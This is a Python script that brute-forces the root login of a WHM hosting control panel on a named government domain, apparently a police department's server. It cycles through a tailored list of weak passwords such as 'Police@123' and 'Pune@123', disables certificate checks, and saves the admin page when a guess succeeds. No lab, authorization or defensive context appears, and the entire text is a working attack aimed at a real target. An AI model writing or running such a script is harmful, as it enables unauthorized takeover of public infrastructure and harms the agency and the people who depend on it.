import requests, re, time
requests.packages.urllib3.disable_warnings()
base="https://whm.punepolice.gov.in"
pwds=["root","admin","admin123","Admin@123","Password@123","password","P@ssw0rd","Passw0rd1",
"123456","12345678","123456789","welcome","Welcome1","Welcome@123","root123","Root@123",
"toor","test123","Test@123","pune123","Pune@123","police123","Police@123","cyber123",
"Cyber@123","india123","India@123","changeme","letmein","qwerty","Qwerty@123","admin@123",
"admin2024","admin2025","admin2026","maharashtra","Maharashtra@1","govindia","Gov@123",
"whm123","WHM@123","server123","Server@123","hosting1","Hosting@1"]
s=requests.Session(); s.verify=False
for i,p in enumerate(pwds,1):
    try:
        s.get(base+"/",timeout=15)
        r=s.post(base+"/",data={"user":"root","pass":p},timeout=20,allow_redirects=True)
        title=re.search(r"<title>([^<]*)</title>",r.text)
        title=title.group(1).strip() if title else ""
        if title and title!="WHM Login":
            print(f"[{i}] HIT root/{p} title={title!r} url={r.url}")
            open("whm_hit.html","w").write(r.text)
            break
        err=re.findall(r'(?:error|invalid|incorrect|denied|Sorry)[^<]{0,80}',r.text,re.I)
        print(f"[{i}] root/{p} -> {title!r} err={err[:1]}")
    except Exception as e:
        print(f"[{i}] root/{p} ERR {str(e)[:60]}")
    time.sleep(3)
print("done")
